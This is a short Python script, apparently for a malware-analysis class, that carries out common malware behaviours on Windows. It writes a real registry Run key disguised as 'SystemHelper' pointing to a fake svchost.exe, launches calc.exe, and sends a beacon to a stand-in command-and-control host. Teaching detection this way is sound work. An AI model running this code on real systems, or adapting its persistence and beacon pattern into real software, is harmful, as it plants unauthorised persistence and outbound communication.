#!/usr/bin/env python3
"""Simulated malware behaviors for an isolated classroom VM only."""

import subprocess
import time
import urllib.request
import winreg


def write_persistence():
    """Simulate writing registry persistence."""
    try:
        key = winreg.HKEY_LOCAL_MACHINE
        subkey = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
        handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(
            handle,
            "SystemHelper",
            0,
            winreg.REG_SZ,
            r"C:\Windows\Temp\svchost.exe",
        )
        winreg.CloseKey(handle)
        print(r"[+] Persistence entry written to HKLM\...\Run")
    except Exception as exc:
        print(f"[-] Persistence write failed: {exc}")


def spawn_helper():
    """Simulate creating a child process."""
    try:
        subprocess.Popen(["calc.exe"], shell=True)
        print("[+] Helper process spawned (calc.exe)")
    except Exception as exc:
        print(f"[-] Helper spawn failed: {exc}")


def call_home():
    """Simulate C2 communication."""
    try:
        url = "http://c2.example-test.local/beacon?id=42"
        request = urllib.request.Request(url)
        response = urllib.request.urlopen(request, timeout=5)
        print(f"[+] C2 communication: {url} -> {response.status}")
    except Exception as exc:
        print(f"[-] C2 call failed: {exc}")


def main():
    print("[*] Simulated malware sample starting...")
    write_persistence()
    time.sleep(1)
    spawn_helper()
    time.sleep(1)
    call_home()
    print("[*] Sample finished execution.")


if __name__ == "__main__":
    main()
